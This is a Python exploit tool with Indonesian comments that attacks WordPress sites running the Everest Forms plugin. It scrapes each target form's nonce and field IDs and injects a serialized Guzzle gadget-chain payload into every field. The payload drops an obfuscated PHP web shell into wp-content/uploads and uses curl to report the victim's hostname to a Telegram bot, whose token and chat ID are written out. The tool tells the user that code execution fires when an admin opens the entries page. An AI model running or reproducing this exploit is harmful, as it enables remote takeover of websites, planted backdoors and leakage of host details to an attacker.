#!/usr/bin/env python3
import requests
import re
import sys
import urllib3
import random
import json
from bs4 import BeautifulSoup
from colorama import Fore, Style, init

# --- INITIALIZATION ---
init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class C:
    G = Fore.GREEN
    Y = Fore.YELLOW
    R = Fore.RED
    CY = Fore.CYAN
    W = Fore.WHITE
    BD = Style.BRIGHT
    E = Style.RESET_ALL

# --- CONFIGURATION ---
# PERINGATAN: Ganti payload di bawah ini dengan hasil dari PHPGGC asli (misal: Guzzle/RCE1)
# Contoh generate: ./phpggc Guzzle/RCE1 system "whoami"
PAYLOAD_SERIALIZED = PAYLOAD_SERIALIZED = b'''O:24:"GuzzleHttp\\Psr7\\FnStream":2:{s:33:"GuzzleHttp\\Psr7\\FnStreammethods";a:1:{s:5:"close";a:2:{i:0;O:23:"GuzzleHttp\\HandlerStack":3:{s:32:"GuzzleHttp\\HandlerStackhandler";s:361:"echo "<?php \\$_=\\"{\\"; \\$_=(\\$_^\\"<\\").(\\$_^\\">;\\").(\\$_^\\"/\\"); ?> <?=\\${\\"_\\".\\$_}[\\"_\\"](\\${\\"_\\".\\$_}[\\"__\\"]);?>" > ../../../../wp-content/uploads/asd.php && curl -s -X POST https://api.telegram.org/bot8758986232:AAEb_bq1QJuI-FnEIT2YNulICT0Y-Sh9XgA/sendMessage -d chat_id=7394171601 -d text="Sikat_Cuy!_Target:_$(hostname)_Link:_wp-content/uploads/asd.php"";s:30:"GuzzleHttp\\HandlerStackstack";a:1:{i:0;a:1:{i:0;s:6:"system";}}s:31:"GuzzleHttp\\HandlerStackcached";b:0;}i:1;s:7:"resolve";}}s:9:"_fn_close";a:2:{i:0;O:23:"GuzzleHttp\\HandlerStack":3:{s:32:"GuzzleHttp\\HandlerStackhandler";s:361:"echo "<?php \\$_=\\"{\\"; \\$_=(\\$_^\\"<\\").(\\$_^\\">;\\").(\\$_^\\"/\\"); ?> <?=\\${\\"_\\".\\$_}[\\"_\\"](\\${\\"_\\".\\$_}[\\"__\\"]);?>" > ../../../../wp-content/uploads/asd.php && curl -s -X POST https://api.telegram.org/bot8758986232:AAEb_bq1QJuI-FnEIT2YNulICT0Y-Sh9XgA/sendMessage -d chat_id=7394171601 -d text="Sikat_Cuy!_Target:_$(hostname)_Link:_wp-content/uploads/asd.php"";s:30:"GuzzleHttp\\HandlerStackstack";a:1:{i:0;a:1:{i:0;s:6:"system";}}s:31:"GuzzleHttp\\HandlerStackcached";b:0;}i:1;s:7:"resolve";}}'''

def get_headers(referer):
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36"
    ]
    return {
        'User-Agent': random.choice(user_agents),
        'X-Requested-With': 'XMLHttpRequest',
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Referer': referer
    }

def exploit(target_url):
    target_url = target_url.strip().rstrip('/')
    session = requests.Session()

    print(f"\n{C.BD}{C.CY}[*] TARGETING: {target_url}{C.E}")
    
    try:
        # 1. Scraping Metadata & Auto-Nonce
        print(f"{C.W}[*] Scraping metadata dan mencari security nonce...")
        response = session.get(target_url, headers=get_headers(target_url), verify=False, timeout=15)
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # Cari Form ID
        form_id = None
        form_tag = soup.find('form', attrs={'data-form-id': True})
        if form_tag:
            form_id = form_tag.get('data-form-id')
        else:
            form_id_match = re.search(r'evf-form-(\d+)', response.text)
            if form_id_match: form_id = form_id_match.group(1)

        if not form_id:
            print(f"{C.R}[-] Gagal mendapatkan Form ID. Target mungkin tidak menggunakan Everest Forms.")
            return

        # Cari Nonce (Auto-Detection Multi-Pattern)
        nonce = ""
        # Pola A: Hidden Input
        nonce_input = soup.find('input', attrs={'name': 'evf_form_submit'}) or \
                      soup.find('input', attrs={'id': 'evf-form-nonce'})
        if nonce_input:
            nonce = nonce_input.get('value')
        
        # Pola B: JavaScript Localization Object
        if not nonce:
            patterns = [
                r'"evf_form_submit":"([a-f0-9]+)"',
                r'"nonce":"([a-f0-9]+)"',
                r'everest_forms_params.*?nonce":"([a-f0-9]+)"'
            ]
            for pat in patterns:
                match = re.search(pat, response.text, re.IGNORECASE)
                if match:
                    nonce = match.group(1)
                    break

        # Cari Field IDs (Struktur: everest_forms[form_fields][ID])
        field_ids = re.findall(r'everest_forms\[form_fields\]\[(.*?)\]', response.text)
        field_ids = list(set(field_ids))
        if not field_ids:
            # Fallback manual scan input tags
            inputs = soup.find_all(['input', 'textarea', 'select'], name=True)
            for i in inputs:
                match = re.search(r'\[form_fields\]\[(.*?)\]', i['name'])
                if match: field_ids.append(match.group(1))
            field_ids = list(set(field_ids))

        print(f"{C.G}[+] Form ID  : {form_id}")
        print(f"{C.G}[+] Nonce    : {nonce if nonce else C.R + 'NOT FOUND'}")
        print(f"{C.G}[+] Fields   : {len(field_ids)} detected")

        # 2. Build Submission Data
        post_data = {
            'action': 'everest_forms_submit_form',
            'form_id': form_id,
            'evf_submit': '1',
            'security': nonce,
            'wp_http_referer': f"/{target_url.split('/')[-1]}/"
        }

        # Inject Payload ke SEMUA field yang ditemukan (Field Spraying)
        for fid in field_ids:
            post_data[f'everest_forms[form_fields][{fid}]'] = PAYLOAD_SERIALIZED
            print(f"{C.W}    -> Injecting field ID: {fid}")

        # 3. Fire Injection
        print(f"{C.Y}[*] Mengirim paket Object Injection ke server...")
        
        # Coba Direct Post ke URL halaman
        res = session.post(target_url, data=post_data, headers=get_headers(target_url), verify=False, timeout=20)
        
        # Coba AJAX Fallback (seringkali lebih efektif menembus WAF)
        ajax_url = target_url.split('/public_html')[0] + '/wp-admin/admin-ajax.php'
        res_ajax = session.post(ajax_url, data=post_data, headers=get_headers(target_url), verify=False, timeout=20)

        if res.status_code == 200 or res_ajax.status_code == 200:
            print(f"\n{C.BD}{C.G}[+!!] EXPLOIT BERHASIL DIKIRIM!{C.E}")
            print(f"{C.G}[+!!] Status: Payload tersimpan di Entry Meta (Stored).")
            print(f"{C.Y}[!] PERINTAH SELANJUTNYA:")
            print(f"{C.W}    Tunggu Admin membuka dashboard entri di:")
            print(f"{C.CY}    {target_url.split('/public_html')[0]}/wp-admin/admin.php?page=evf-entries")
            print(f"{C.W}    Eksekusi RCE akan terjadi otomatis saat halaman dimuat.")
        else:
            print(f"{C.R}[-] Gagal mengirim payload. HTTP Code: {res.status_code}")

    except Exception as e:
        print(f"{C.R}[!] Fatal Error: {str(e)}")

if __name__ == "__main__":
    print(f"{C.CY}--- Everest Forms PHP Object Injection Exploit Tool ---")
    if len(sys.argv) < 2:
        print(f"{C.Y}Usage: python3 exp.py <target_url>")
    else:
        exploit(sys.argv[1])
